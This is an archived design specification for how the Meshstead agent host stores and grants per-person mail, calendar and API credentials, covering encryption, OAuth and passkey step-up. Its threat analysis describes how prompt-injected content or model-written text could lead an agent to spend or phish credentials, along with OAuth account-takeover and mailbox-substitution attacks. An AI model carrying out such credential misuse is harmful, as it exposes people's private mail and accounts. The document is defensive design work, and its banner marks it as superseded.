# Meshstead: per-person connections and secrets (design)

> **ARCHIVED REFERENCE (2026-11-15).** Superseded by `2026-11-15-connections-simplification.md`, which Jeff adopted: the existing approval card is the v1 permission model and only six floors are non-negotiable. This document is kept for its threat analysis and review history; do not plan from it.

Status: revision 7, 2026-11-15 (owner's second round: task send authorizations, §5b): the **core spec** (milestones C0–C4, plus the C6–C7 credentialed runs it
gates), after design reviews 1–3 (`.superpowers/design-review-{1,2,3}.md`). Review 3 cleared C0–C2 for
planning once R3-I1 was fixed (it is, §12). Two parts that are not ready moved to their own specs, each
marked "NOT ready for planning": **member grants** (`2026-11-15-member-grants-design.md`, C5a–C5b) and
**an agent's own mailbox** (`2026-11-15-agent-mailbox-design.md`, C8). The hooks they plug into are in §7.
Finding ids (C-1, I-5, N-8, R3-I1, m-3 …) are cited where a section changed; review 2's findings still open
are gated in §12a. Docs only. It
builds on main design §8 ("Credentials"), roadmap §2 (`manage_connections`), roadmap §3a (who may approve),
M1c and M3, skills §6 and §10.7, deployment §5–§6 and dev workspaces §6. Changes to earlier specs: §13.
Rulings with their reasons and cost if wrong: §15. Owner-only questions: the end.

## Why

An agent that can read your mail, keep your calendar and run your scripts is the reason to run one. The
hard part has been getting a credential to it. In other agent hosts people copy secrets from a password
manager into a config file over ssh, or paste them into chat, where they end up in the transcript, the model
provider's logs and every backup. Getting a Google OAuth client at all means an afternoon in a cloud console.
Meshstead makes the **smooth path the safe path**:

- An agent that needs a connection asks for it in the chat; a card takes the person to a page on Meshstead's
  own address, and the secret goes from the browser to the core and into no transcript, prompt or log.
- Mail and calendar have a guided setup a self-hoster can follow with no Google console experience, and an
  easy non-OAuth default where the provider has one.
- Every credential belongs to one person, is used only in turns that person speaks (or explicitly
  granted), and is never handed to a model.

**Owner rulings this design builds on (not reopened):** a connection is owned by exactly one person. The model
never holds a secret: tools resolve the account from who is speaking, never from a skill, note, message or
tool result. Sandbox runs and agent-written MCP servers get only the speaker's (or delegated) secrets, as
environment variables of that child process, minted per run. The circle owns model provider keys. One
person's mail and calendar come first and a second person's later, through the same model.
Production-grade safety floor. An agent's own mailbox (agent-mailbox spec) keeps the first ruling: it is
owned by one person, its **keeper**, and bound to one agent.

**Principles (owner stance, 2026-11-15).** *The human is responsible for what their agent does; the framework
provides the capability.* So:
- **Autonomy is a dial owned by the accountable person** (§5a): a conservative default, raised knowingly with
  a passkey step-up, a plain-language acknowledgement, an audit row, a visible log and a kill switch.
  Lowering a dial is one tap.
- **The line is whose risk it is.** A person may accept risk for their own resources (their mailbox, their
  agent's sends, their standing rules, their secrets in their own runs). Nobody can waive another person's
  privacy or safety: other members, customers, third parties.
- **Fixed floors, not dials:** the model never holds a secret; no reveal path; per-person isolation; inbound
  sender authentication; loop and auto-reply protection. Reviewers' security findings set the dials'
  default values and these floors.

**Goals.** (1) The connect card and the guided setup are the normal way in. (2) No plaintext secret in any
stored record, event, message, log line, span, prompt, backup without its key, or process argument. (3)
Losing the key costs reconnecting, never data. (4) Prompt-injected content can't spend a credential without a
person seeing exactly what will happen.

**Non-goals.** End-to-end encryption against the install's own operator (jobs need tokens while the owner
sleeps). A general secrets manager. Write egress for git (dev workspaces §6 keeps that).

**Anti-goals.** A secret in the transcript "just this once". An account chosen by the model. A credential that
outlives its stated lifetime because cleanup failed silently. A setup path only its author can follow.

## 0. What exists today (checked against `src/` and `deploy/` at origin/dev 979eb20)

Planning must not assume more than this.

- **Exists:** arguments scrubbed before storage (`DecideNextHandler` → `SecretForms.Scrub`) with the
  fail-closed `Unchecked` path; `IKnownSecrets` (provider keys, sandbox token); `web_fetch`'s
  `KeyShapes.Carries` and `GuardedConnector`/`UrlGuard` (public addresses only); `ScrubbingChatClient`;
  `Telemetry.cs` (path, query, user agent dropped; outgoing HTTP untraced; exception type only); provider
  keys under ASP.NET Data Protection with the ring in `/data/keys`, which `deploy/backup.sh` writes beside the
  dump; approvals that park the turn with a per-card audience; `ReadPrivate` derived from history, steps and
  the summary; `TurnOutputs.For` **narrowing** a private-read turn's outputs to the audience members who may
  see that output (not refusing them); the conversation reader showing the model a call's result **only when
  every member of the turn's audience may see it** (`VisibilityPolicy.UsableFor`), so a `Person(owner)`
  result in a room with a second person is withheld from the model itself (N-5); `ThreadEraser` (which tombstones the stream); `RoomAudit`; the sandbox (uid 10001,
  `NetworkMode = "none"`, long-lived per-workspace containers).
- **Does not exist:** antiforgery tokens (the API's only CSRF defence is the `meshstead.auth` cookie's
  `SameSite=Lax`); a session id (the Identity cookie is stateless, 30 days, sliding); step-up, `auth_time` or
  a user-verification setting; the `meshstead` CLI, `install`, `doctor`, scripted restore (restore is five
  manual commands in the README); hashed tokens (the setup token is compared as issued with
  `FixedTimeEquals`; the sandbox token is a plain environment variable on both sides); TLS between core and
  sandbox (`http://sandbox:8090` with a bearer token); a one-shot run container (`RunRequest` is `Command,
  Stdin, TimeoutSeconds, Checkpoint, CommandSeconds`); per-run egress; previews; person removal; a memory
  adapter; Telegram; **jobs and agent-initiated turns, and a real `InitiatedBy`**: it is hard-coded to
  `[Person, speaker]` at all four construction sites (`TurnContextBuilder`, `TurnLoader`, `ApprovalHandlers`,
  `TurnContextWire.ToContext`) and `TurnContextWire` doesn't carry it (N-4); an approval card shown to anyone
  outside the thread's room. The `meshstead.auth` cookie is not `__Host-` prefixed; rename it when identity
  is next touched (m-8).
- **Runs on Docker Compose** (`deploy/compose.yaml`; the core container runs as `USER app`, read-only root,
  only `/data` mounted, on the `default`, `db` and `sandbox` networks); the environment file is `deploy/.env`.

## 1. Encryption at rest and key policy

**Decision: envelope encryption under one install key-encryption key (KEK) kept outside the data volume, the
database and the backup set; a fresh data key (DEK) per secret version; a recovery key as the KEK's only
backup.**

- **Construction** (`SecretBox`, .NET `AesGcm` only). The payload is JSON: the secret material **and its
  binding** (kind, hosts, provider subject, granted capabilities). It is encrypted with AES-256-GCM under a
  random DEK used once; the DEK is wrapped with the KEK under its own random nonce. **Both operations carry
  associated data (N-8):** the payload's binds format, org, owner kind and owner id (m-6), purpose, **the id
  of the referencing record** (the `Connection`, `HeldSecret` or `OAuthClient` that points at the blob) and
  the blob version; the wrap's binds the same plus `KekId`. **The caller supplies these expected values from
  the record it resolved; the blob's own columns are never their source**, so a writer who repoints Amanda's
  `Connection.SecretBlobId` at Jeff's blob gets a failed decrypt. Encoding is fixed-width and binary
  (16-byte ids, 1-byte enums, 4-byte length prefixes for anything variable), never joined text. The
  resolver uses the binding from the **decrypted payload**; the plain fields on `Connection`/`HeldSecret`
  are display copies, and a mismatch is refused and audited (I-10). A writer who restores an older blob of
  the same record gets that record's own older token: accepted, since such a writer can already change
  roles.
- **Where the KEK lives.**

  | Mode | KEK | Reached by |
  |---|---|---|
  | Self-host (today's compose) | 32-byte files named by `KekId` in `/etc/meshstead/keys/` on the host, mode 0400, owned by the uid the core container runs as (the image's `app` user; C1b fixes the uid). **The directory** is bind-mounted read-only at `/run/secrets/meshstead-keys` (N-9), so two KEKs are readable during rotation. Never `deploy/.env`, never `/data`, never the backup directory; excluded by name from deployment §5's "configuration" part. | The core. Not the sandbox container or uid. |
  | Self-host, later | The same KEK sealed to the host's TPM2 with systemd credentials. | Stolen disks then don't yield it. |
  | Hosted cell | A per-cell key in the platform's key service; the cell calls wrap/unwrap and never holds it. | The cell's KMS credential, scoped to that key. |
  | Sandbox on a second host | Nothing: no KEK, DEK or ciphertext; only a run's minted values, in memory and the run's tmpfs, for the run. | — |

  `IKeyWrap` (file; later TPM, KMS, Vault/OpenBao transit) is the provider interface.
- **Creating it on an existing install** (the core can't write outside `/data`): `deploy/keys.sh init`, run
  once by the operator on the host like `backup.sh` today. It writes the KEK, prints the recovery key (base32
  groups with the key id and a checksum), asks the operator to type the last group back, and only then
  writes a `confirmed-<KekId>` marker beside the key, which the core reads to show "recovery key confirmed on
  <date>" in Admin → System. `keys.sh show` prints it again. The web app never shows the recovery key. Until
  a KEK is present, provider keys are still entered and stored on Data Protection as today (an upgrade must
  not break model-key entry, N-9), and only the new secret kinds (connections, held values, OAuth client
  secrets) are refused, saying why. A fresh install's README and first-run page say to run `keys.sh init`
  (m-13). The deployment CLI later absorbs `keys.sh`.
- **Migration** of provider keys into `SecretBox` happens at the first start that finds a KEK. The Data
  Protection payload is **kept for one release** so a rollback still reads it, then removed.
- **Backups.** The database dump carries ciphertext and wrapped DEKs plus an index of the `KekId`s they need;
  the set never carries the KEK. Restore on the same host finds the file. On a new host the scripted restore
  (C1b) asks for each needed recovery key, or runs `--without-secrets`, which restores everything else and
  marks every secret unreadable. The Data Protection ring now guards only the sign-in cookie, so it **leaves
  the backup set**: a stolen backup must not let anyone forge a cookie for the live install. A restore signs
  everyone out; passkeys sign them back in.
- **Two commands for two cases (I-12).** *Rotation* (`keys.sh rotate`, yearly): the script adds the new KEK
  file and its confirmed marker; an admin presses "Re-wrap now" in Admin → System (or the core does it at
  its next start); the core re-wraps every DEK in resumable batches and writes a `RewrapDone(oldKekId)`
  record and a file `/data/keys-status/rewrap-<oldKekId>.done`, which the script reads through `docker
compose run --rm core cat …` (as `backup.sh` reads the key ring today) in `keys.sh rotate --finish` before
deleting the old file (N-9, m-2). Backups from
  before still need the old recovery key; Admin → System lists which. *Exposure* (the KEK, a backup or
  the database may have leaked): rotation doesn't help, since whoever has the old KEK and a copy has the
  secrets. The procedure is **revoke and reconnect everything**: a bulk action that revokes every OAuth grant
  at its provider, marks every connection `needs-reconnect`, deletes every held value and provider key, tells
  every owner, and then rotates. C1b ships it for provider keys; C2b extends it to connections and C3 to
  provider revocation, each with its test (N-9).
- **If the KEK is lost.** Connections show "needs reconnecting", provider keys "enter it again" (today's
  `UnreadableKey`), held values are gone. Messages, memories, files and settings don't depend on it.
- **Fingerprints** shown to an owner are 6 characters of HMAC-SHA256 over the value, salted per secret, under
  a fingerprint key that is a random key **wrapped by `IKeyWrap` like a DEK** (so a hosted cell, which never
  holds the KEK, has one too); separate keys, by distinct labels, for fingerprints and the exact-match index
  (§8) (M-9, m-5).

**Rejected.** *Data Protection for connection secrets*: its ring guards sign-in, sits unencrypted in the data
volume and beside the dump; backup separation and KMS wrapping would be retrofits (cost if wrong: low, the
format is versioned). *An external secret store by default*: another stateful service for a three-container
household install; it stays a plug-in behind `IKeyWrap`. *Per-person keys*: the same core decrypts every
person's keys for their jobs, so they add rotation surface, not confidentiality; *person-held keys* (passkey
PRF) fail because jobs run while the owner is away. *KEK in `deploy/.env`*: it is backed up and visible in
`docker inspect`.

## 2. Data model

Marten documents, not events: documents are deleted in place, the events of a stream only by tombstoning the
whole stream, and a secret's life is not a stream's (M-1). No Wolverine message carries a secret value
(durable envelopes and dead letters keep bodies in Postgres): messages carry ids only.

| Document | Holds | Never holds |
|---|---|---|
| `SecretBlob` | Id, OrgId, OwnerKind, Owner, Purpose (`connection`, `held`, `provider`, `oauth-client`), Format, KekId, WrappedDek and PayloadCiphertext (each with its 16-byte GCM tag), WrapNonce, PayloadNonce, Version, CreatedAt. Columns are for lookup only, never the source of the associated data (§1). | Plaintext. Its own table. Older versions are deleted in the commit that writes a new one (M-7). |
| `Connection` | Id, OrgId, Owner, Kind (`google`, `jmap`, `imap`, `oauth:<provider>`), Label, Account (owner-visible only), display copies of Subject, Hosts and Granted capabilities (§3f), Status (`ok`, `needs-reconnect`, `revoking`, `revoked`, `unreadable`), AccessExpiresAt, LastRefreshAt, LastUsedAt (at most once a minute), LastErrorClass, SecretBlobId, OAuthClientId | Tokens, passwords, provider error text. |
| `HeldSecret` (C6) | Id, OrgId, Owner, Name, Kind (`text`, `file`), display copy of Hosts, Lifetime (`reply`, `chat`), ThreadId, TurnId, ExpiresAt, SecretBlobId | The value. |
| `OAuthClient` | Id, Provider, ClientId, SecretBlobId, CreatedBy, SelfTestedAt | — |
| `OAuthPending` | Hash of the state, PKCE verifier, Person, hash of the flow cookie (§4), capabilities, card reference, return path, ExpiresAt (10 min). Deleted on use. | The authorization code. |
| `ConnectLink` | Hash of the nonce, intended Person, purpose (card, setup link, reconnect), card reference, ExpiresAt, UsedAt | — |
| `RunGrant` (C6) | Person, ConnectionId or HeldSecretId, Capability, TurnId, RunId, ExpiresAt (≤ the run's budget) | The value. |
| `ConnectionUse` | ConnectionId, TurnId, Tool, Capability, Speaker, GrantId (when used through a grant), At. Kept 90 days. | Arguments, content. |
| `ConnectionAudit` | Id, OrgId, ConnectionId, Owner, Actor, Kind, At. Ids and enums only, kept like `RoomAudit` (after deletion, no expiry). | Names, addresses, labels, scopes text, values. |
| `TaskSendAuthorization` (§5b) | Id, OrgId, Owner, ConnectionId, ProviderThreadId, Recipients, Subject, Condition (`no-reply-within`, days), approved Text, Attachments, MaxSends, SentCount, ExpiresAt, NextCheckAt, TermsMac, CreatedFromTurn, State, RevokedAt | The third party's mail |
| `StepUpChallenge` (§5) | Person, ActionHash, Challenge, ExpiresAt (2 min), UsedAt | — |

**Retention and erasure.**
- *Owner or admin removes a connection (I-8):* status `revoking` at once (the resolver refuses it from that
  commit), its grants and standing rules end, jobs that use it get a notice. A durable
  `RevokeConnection(id)` message (ids only) decrypts the blob and revokes at the provider (POST body, never a
  query string), retrying with backoff for up to 24 hours. On success, or at the deadline, the blob is
  deleted and the row becomes `revoked` (kept 90 days for the use list). If revocation never succeeded, the
  owner is told "remove it at Google too", with the link. Token and password kinds can't be revoked from here:
  the blob goes at once and the dialog says "also remove it at <provider>".
- *Chat or room deleted:* `chat`-lifetime held values go in the same erase (`ThreadEraser`). *Turn ended:*
  `reply`-lifetime values are deleted on **every** end of a turn (completed, failed, timed out, sent away,
  passed, skipped, abandoned), with an `ExpiresAt` sweep as the backstop.
- *Person removed* (no removal exists; requirement on that design): every connection removed as above, every
  held value erased, every grant to or from them ended, every request to or from them closed.
- `CheckConnection` and `RevokeConnection` for a connection that no longer exists do nothing (M-13).
- *Backups* keep deleted ciphertext for `Meshstead:Backup:Days`, readable only with the KEK; the delete dialog
  says so.

## 3. Getting a credential in

Every way in ends in a `SecretBlob` written by an HTTP endpoint inside one Marten transaction, never by a
message handler. **Every state-changing API route**, not only the secret ones (N-11), goes through one
middleware: a custom request header (`X-Meshstead-Request: 1`), `Origin` equal to `PublicUrl` or
`Sec-Fetch-Site: same-origin`, and `Content-Type: application/json` (a file as base64 inside it), never
multipart or a form. So no same-site sibling page can approve a send card, answer a grant request, confirm a
paused share, remove a connection or submit a value without a CORS preflight the core refuses (I-3). A test
enumerates every non-GET route. The connect page, the request page and every card's host page send
`Content-Security-Policy: frame-ancestors 'none'`. Dev-workspace previews,
when they exist, must be on a different registrable domain from `PublicUrl` (a requirement on dev workspaces
§7). Request bodies are read raw (no model binding, so no validation message can echo a value), and HTTP
logging never covers these routes.

### 3a. Entering a token on My connections (C2b)

For providers with a scoped token (Fastmail JMAP) or an app password (IMAP), the person adds the connection on
My connections: a masked field (`type=password`, `autocomplete=off`, no spellcheck service sees it, show
toggle, cleared after sending, never in drafts), step-up (§5), then the self-test (§3f). A value under 8
characters is refused (`SecretForms.MinLength`; shorter values can't be scrubbed, M-11).

### 3b. The connect card in chat (`connect:<kind>` only until C6)

The tool `request_connection` (offered when the agent has a tool that needs a connection kind the speaker
lacks) takes `kind` (from the server's list of connectable kinds) and `why`. It parks the turn like an
approval: `ConnectionRequested` on the turn stream, Owner = speaker, Audience = **the speaker alone**, even in a
shared room (others see "Waiting for Jeff"). It expires like an approval card and is cancelled when its turn
ends.

The card has two visibly separate parts, because model-written text can phish (I-4):
- **What Meshstead knows** (server-rendered, fixed layout): the agent, the room, who is asked, the provider
  and the capabilities requested in words, from the server's catalog.
- **What the agent says**, quoted and labelled: `why`.
- **Connect** (opens the bound page, §3c) or Decline. The agent's result is fixed text: "Jeff connected
  Gmail (read)"; "Jeff declined"; "the request expired". The agent never sees an address, token or id.

Rate limits (M-10): 3 cards per turn and 10 per chat per hour; 10 value submissions, 10 connect-page opens,
5 OAuth starts and 5 step-ups per person per 10 minutes.

### 3c. The bound connect page (C2c)

Every Connect button and every link goes first to `{PublicUrl}/connect/{nonce}`, never straight to a provider.
This is the MCP specification's rule for URL-mode elicitation and the fix for cross-app OAuth account takeover
(Alice starts a flow, gets Bob to finish it, and binds his account to her; in a shared room the link is in
front of everyone).

- The nonce is 256-bit, single use, 10 minutes, stored hashed in `ConnectLink`, bound to **one intended
  person**, never pre-authenticated, carrying no secret.
- The page needs a signed-in session and checks `session.person == link.person`; anyone else gets "This link
  is for someone else", and the attempt is audited. It shows (server-rendered) provider, capabilities, the
  asking agent and room, and **Continue**. Only Continue (a secret route, §3) creates the OAuth state, so a
  prefetch or a stray click can't start a consent. The page sends `Referrer-Policy: no-referrer` (M-6).
- **"Ask someone else"** (from a card or My connections) makes a link for a named member with a login, never
  an anonymous link. The holder signs in, connects or enters the value, and it becomes **their** connection
  (one owner); the page offers a grant back to the asker (member-grants spec, from C5a), which the holder confirms.
  For circle secrets (an OAuth client secret, a model key) an admin makes the link, and the value waits in
  "Approval needed" until an admin approves it with step-up.
- On a channel that can't hold a masked field (Telegram, M2), the card is this link.
- The **member request page** of the member-grants spec uses the same nonce rules, bound to the owner.

### 3d. Text and file cards (`ask_for_credential`, C6, when something can use them)

Held values are used only by credentialed runs, so this card arrives with them (I-13). Arguments: `name`
(`^[A-Z][A-Z0-9_]{1,63}$`, not `PATH`, `HOME`, `LD_*`, `MESHSTEAD_*` or another reserved name), `service`,
`why`, `kind` (`text` or `file`).

- **Hosts come from the server, not the model (I-4).** A catalog of known services (Fastmail, GitHub, …)
  supplies the hosts for a named service. A service outside the catalog shows its hosts as "Meshstead does
  not recognise this address", and a host that appears only in outside content is marked as recipients are
  (§6). **In a turn that is not clean (§6), a card for a non-catalog host is refused** with "ask again in a
  fresh message".
- The field carries a fixed server label: "an API key or token, never an account password". A request whose
  hosts include a provider sign-in domain, or whose service names a provider Meshstead connects by OAuth, gets
  no field: the card offers that provider's Connect.
- **Declared requirements.** An extension declares `requires_secrets: [{name, service, kind}]`; running it
  with a name unset raises the card from the declaration. The "declared by <extension> v<n>" line appears in
  the server-rendered half **only for an extension an admin approved by content hash**; others show the
  request as the agent's.
- If the speaker already holds that name for the same hosts, no card: the result says it is already
  provided. Different hosts always show a card. The catalog ships with Meshstead; an admin adds entries
  with step-up and an audit row (m-10).
- Files: at most 256 KB, stated on the card (M-15). Only kinds something can use are accepted: an ssh key is
  refused until ssh egress exists (I-13).
- The agent's result is fixed text: "Jeff provided FASTMAIL_TOKEN for this chat; name it in `credentials`."

### 3e. Lifetime of a held value (C6)

| Choice | Lasts until |
|---|---|
| For this reply | Any end of the turn (§2) |
| For this chat | The chat is deleted, or 30 days after last use |
| Save to my connections | Removed (step-up to save) |

The card preselects **the person's last choice for that service**, and otherwise the default the owner sets
(parked question P1, dial D5). A name is looked up narrowest first: reply, chat, the speaker's connections, grants.

### 3f. A secret pasted into a normal message

- **Web.** The composer runs the shape check before sending; the server repeats it as the authority. Shapes:
  today's `KeyShapes` plus a Fastmail API token (I-15), and exact matches of **the poster's own** connection
  secrets (from C2b) and held values, never anyone else's (no cross-person oracle, I-9; m-4). A Google
  app-password shape (four groups of four letters) also matches ordinary sentences, so it only **warns**
  unless the message is that token alone (m-3). On a block the message is not stored; the client offers *Save it securely* (for a catalog kind, opens §3a
  prefilled; the message is stored with the value replaced by `[a key, saved to your connections]`), *Edit*,
  and, subject to dial D3 (Question 4), *Send as text* for false positives. Checks are rate-limited with the value
  submissions.
- **A channel that already handed the text to a third party** (Telegram): the stored and prompted message has
  the match replaced by `[removed: looks like a key]`, and a private reply says "Telegram still has a copy;
  delete it there and replace the key."

### 3g. Connecting mail and calendar

**Capabilities**, chosen at connect time, narrowest by default, mapped to the provider's scope where one
exists:

| Capability | Google scope | Fastmail JMAP token | IMAP app password |
|---|---|---|---|
| `mail.read` (default) | `gmail.readonly` (restricted) | read-only, Email | the provider can't enforce it |
| `mail.organize` | `gmail.modify` (restricted) | Email | " |
| `mail.send` | `gmail.send` (sensitive) | Email submission | " |
| `calendar.read` | `calendar.events.readonly` | CalDAV app password | — |
| `calendar.write` | `calendar.events` | " | — |

Widening needs step-up and a new consent. **Narrowing is local only (I-14a):** with incremental authorization
Google still holds the wider grant, so the page says "Meshstead will only use…; to remove it at Google too,
Reconnect", and Reconnect revokes and consents again with the narrower set, except that with a shared `sub`
(§4) it doesn't revoke while another connection uses the grant, and says so (m-7). Google's consent screen has
checkboxes; the core records what was **granted** and the page shows any gap. The wizard tells members to
tick every box shown.

**Every connection client goes through `GuardedConnector` (I-5):** public addresses only (rebinding-safe), no
redirects followed, the credential sent only to hosts recorded at connect time. **Mail protocols (N-12):**
IMAP 993 and SMTP 465 with implicit TLS, or 143/587 only with STARTTLS required before any credential; the
certificate validated against the recorded host; no plaintext authentication and no fallback; the socket
opened through the same address guard. CalDAV is HTTPS through the guarded handler. A JMAP session's `apiUrl`,
`downloadUrl` and `uploadUrl` must fall inside those hosts or the connection is refused. A mail server on the
LAN needs an admin-set allowlist entry (Admin → Connections setup, step-up, audited). OAuth provider
descriptors in a plug-in need step-up to install and get an audit row (I-16).

**Easy defaults, no OAuth client.**
- *Fastmail and other JMAP providers:* a scoped API token the person makes at their provider (Fastmail has no
  tokens on its Basic plan). On save the core reads the JMAP session and records what the token allows; a
  send without submission is refused locally.
- *IMAP/SMTP with an app password*, Gmail included (needs 2-Step Verification; a Workspace admin can block
  app passwords). The card says: an app password opens the whole mailbox including sending and deleting, so
  Meshstead's choice is enforced only by its own tools; Google Calendar needs the Google path. An admin switch
  turns this option off (default on).

**Google: the household path, guided.** Bring your own OAuth client; Google has no API to create one. The
path (Home Assistant documents the same): **audience External, publish to "In production", never submit for
verification, accept the unverified-app click-through.** Admin → Connections setup → Google is a dated
checklist naming today's console tabs (Google Auth Platform: Branding, Audience, Clients, Data Access), with a
copy button wherever something must be typed:
1. Create or pick a Google Cloud project (a personal account works). **An existing project and client work
   on day one:** add Meshstead's redirect URI and paste the id and secret.
2. Enable the Gmail API and the Google Calendar API.
3. Branding; **Audience = External** ("Internal" only for a Workspace or Cloud Identity organisation whose
   users are all in it; offered when the admin says so).
4. Data Access: the exact scope list (copy button).
5. **Publish app.** Explained before the person meets the red screen: in "Testing" Google expires refresh
   tokens after 7 days; published but unverified, each person clicks through "Google hasn't verified this
   app" once. An unverified app may have 100 new users over the project's whole life, far above a household.
6. Clients. **Branch on the install's address** (checked first): if `PublicUrl` passes Google's rules
   (https or `http://localhost`, no raw IP, a top-level domain on the Public Suffix List), a **Web
   application** client with `{PublicUrl}/connections/oauth/callback`. Otherwise, subject to Question 5, a
   **Desktop** client and paste-back: the browser lands on a loopback page that won't load, and the person
   pastes its address into the bound page. A LAN-only callback can't be reached from a phone on mobile data;
   the card says "do this at home on Wi-Fi". A new client may take minutes or hours to activate; the
   self-test says so on `redirect_uri_mismatch` or `invalid_client` in the first hours.
7. Paste the client id and secret (admin, step-up).
8. **Self-test:** a real consent through the bound page, one cheap read, a report of what was granted and
   whether a refresh token came back. `invalid_grant` about 7 days after consent shows "your project is
   probably still in Testing: publish it". `admin_policy_enforced` shows "your Workspace admin blocks this
   app; ask them to trust its client id".

Constraints in the wizard: restricted and sensitive scopes above; verification and, for restricted scopes, an
annual assessment if the app ever leaves personal use; at most 100 refresh tokens per account per client
(Meshstead never mints a refresh token per run); Gmail-scoped tokens also die on a password change and after 6
months unused; the device-code flow is not allowed for Gmail or Calendar. The client is the **circle's**;
connections through it are each person's.

**Microsoft** (later plug-in): Entra registration; device-code flow without a redirect URI suits headless
installs; no app-password path. **Hosted** (later, not designed): a product-owned verified Google client
through a redirect relay on the product's domain, with verification, the restricted-scope assessment, a
privacy policy and Google's Limited Use terms.

**Spike S1: verify before relying (start now, beside C0; it needs over 7 days of wall-clock time, I-14e).**
On APPSVR2 with a throwaway Google account and project: unverified published refresh tokens outlive 7 days;
whether Branding's home page, privacy and authorised-domain fields are required; a real domain resolving to a
private address is accepted as a redirect; Calendar scope sensitivity labels; the paste-back mode end to end
(Desktop client, loopback redirect, restricted scopes) on a desktop and a phone; granular-consent checkboxes
and a missed tick; a Workspace account with unverified apps blocked (`admin_policy_enforced`); today's wording
of the warning screen; whether a free Cloud Identity organisation qualifies for Internal. Later, not for S1:
CASA cost and applicability (hosted); Entra details (Microsoft plug-in); the MCP URL-elicitation error code;
whether Vaultwarden implements Secrets Manager (§11).

## 4. OAuth flow

- **Start** is the bound page's Continue (a secret route, §3; step-up only when adding or widening). It sets
  a per-flow random value in a `__Host-meshstead-oauth` cookie (`Path=/`, no `Domain`, `HttpOnly`, `Secure`,
  `SameSite=Lax`, 10 minutes; a `__Host-` cookie with any other path is dropped by browsers, N-10), cleared at
  the callback. A second flow started in another tab replaces the first; paste-back must be finished in the
  browser that pressed Continue. It creates `OAuthPending` with the hashed state, a PKCE S256 verifier,
  the person, **the hash of that cookie** (there is no session id to bind to, I-1), the capabilities and a
  validated relative return path. It redirects with `access_type=offline`, `prompt=consent`,
  `include_granted_scopes=true`, scopes = capabilities + `openid email`.
- **Callback** `GET /connections/oauth/callback`: the state must match a live pending record of the signed-in
  person **and** the flow cookie must hash to its value, once (deleted on use). So the same person's second
  browser can't finish a flow started in the first. `iss` (RFC 9207) must match when sent. Exchange the code;
  **validate the id token** (signature, audience, issuer, expiry) and require `email_verified` before
  recording `sub` and the address (I-14c). Reconnect must return the same `sub`, or it is refused. Granted
  scopes are recorded.
- **Access tokens** are refreshed on use (`ConnectionTokens.AccessAsync`), returning one valid for at least 5
  minutes, under a Postgres advisory lock keyed by the connection. A rotated refresh token is committed before
  the new access token is used. Accepted costs (M-8): the lock pins a database connection during the provider
  call (bounded by a 10-second timeout), and a crash between the provider's answer and the commit can lose a
  rotated refresh token (the connection then needs reconnecting). Plaintext lives only for the call; access
  tokens are cached in the same blob, encrypted.
- **`CheckConnection(connectionId)`**, a scheduled Wolverine message once a day (ids only), refreshes a token
  untouched for 24 hours, so revocation and Testing-mode expiry are found before a morning brief fails.
  Transient errors retry; `invalid_grant` sets `needs-reconnect`, notifies the owner once, and every tool
  that needs the connection answers "Jeff's Google connection needs reconnecting" with a Reconnect card for the
  owner only.
- **Shared Google accounts (I-14b).** Revoking a token revokes the whole grant for that account and client.
  When two connections hold the same `sub` (two members sharing a family account), removal revokes at Google
  only when the last one goes; the dialog says so.
- **Other OAuth providers** are a descriptor in a plug-in (endpoints, scope map, hosts), installed with
  step-up; same flow, same tests.

## 5. Approvals and step-up

Each connection tool declares its capability class; the server derives the target `Person(owner)` from the
resolved connection, never from arguments.

| Class | Examples | Card | Allow for this reply | Always allow |
|---|---|---|---|---|
| read | search, read mail; list events | No (owner speaking; shared room: §7) | — | — |
| organize | label, archive, mark read, draft | Yes | Yes | Yes, per connection and action |
| calendar write, own calendar, no attendees | create, move an event | Yes | Yes | Yes, per calendar |
| send | send, reply, forward; an event with attendees | **Always at the default level** of the send dial (§5a) | No at the default level | No at the default level |
| delete | delete mail or an event | **Always** | No | No |
| credentialed run (C6) | a run with `credentials` | Yes | Placeholder mode only (dial D4) | Only an admin-approved extension script by content hash, and only in a clean turn |

Standing rules stay named-only (engaged-agents ruling) and end with their connection.

**Step-up (new, its own milestone C2a; I-2).**
- *What:* a WebAuthn assertion with `userVerification = required` whose challenge is derived from a hash of
  **the action being confirmed** (kind, target id, a summary of the change) and a server nonce, stored as a
  `StepUpChallenge` (2 minutes, single use). One assertion confirms exactly one action; there is no window a
  stolen cookie can ride.
- *Which actions:* add a connection; widen its capabilities; replace its secret; save a held value as a
  connection; **raise any dial** (§5a); grant lasting access (member-grants spec); enter or replace an OAuth
  client secret or a provider descriptor; add a LAN allowlist entry or a catalog entry; approve a circle
  secret from a setup link. (Window: dial D2.)
- *Why* the token kinds need it: **mailbox substitution**. A stolen cookie that swaps a member's mail token for
  an attacker's would have the agent file private mail into the attacker's account.
- *Lost passkey:* another registered passkey works; otherwise an admin reissues the invite (`ReissueInvite`),
  the person registers a new passkey, and every one of their connections pauses until they confirm it with a
  step-up and a notice to the other admins. A malicious admin can still do this (§10 residual).
- Rate-limited (§3b). The ceremony is the same on a phone.

### 5a. Autonomy dials

Each dial belongs to the person whose risk it is. **Raising** a level: step-up (§5), a plain-language
acknowledgement the person confirms (the words below), an audit row, the dial's visible log, and its kill
switch on My connections → "My agent's autonomy". **Lowering** is one tap. An admin may cap any dial for the
circle, and the operator may set a hard ceiling in the configuration file (workplace installs).

| Dial | Default | Levels above the default (and what the person acknowledges) | Floors that hold at every level |
|---|---|---|---|
| **D1 Sends from my own mailbox** | L0: every send asks; no "allow for this reply", no "always allow". **Task send authorizations (§5b) work at every level, L0 included** | L1: "always allow" sends to this connection's own address ("my agent may email me without asking"). L2: "always allow" sends to addresses I name, one by one ("…to these people"). L3: "allow for this reply" on send, **in clean turns only** ("…several messages in one reply I started myself") | A card-free send never carries content from a record owned by anyone else (another member's data, a grant result, a shared room's records): such a send asks. New-address marking. Sends capped at 30 an hour and 200 a day per connection. Pause sending (kill switch) acts before the next send. The sent log. |
| **D2 Step-up window** | Per action: one assertion confirms one action | A 5-minute window for this person's own connections ("One passkey covers my changes for five minutes"); the same window applies inside the guided first-time setup of one connection (ruling 18, owner to confirm) | Step-up itself (dials are raised with it). Circle and admin actions, and raising a dial, are always per action. |
| **D3 Send-as-text on the paste check** (§3f) | A shape-only match asks "send anyway?" | "Don't ask me about shape-only matches" | An exact match of a secret the install holds is never sent as text (the model would hold it). |
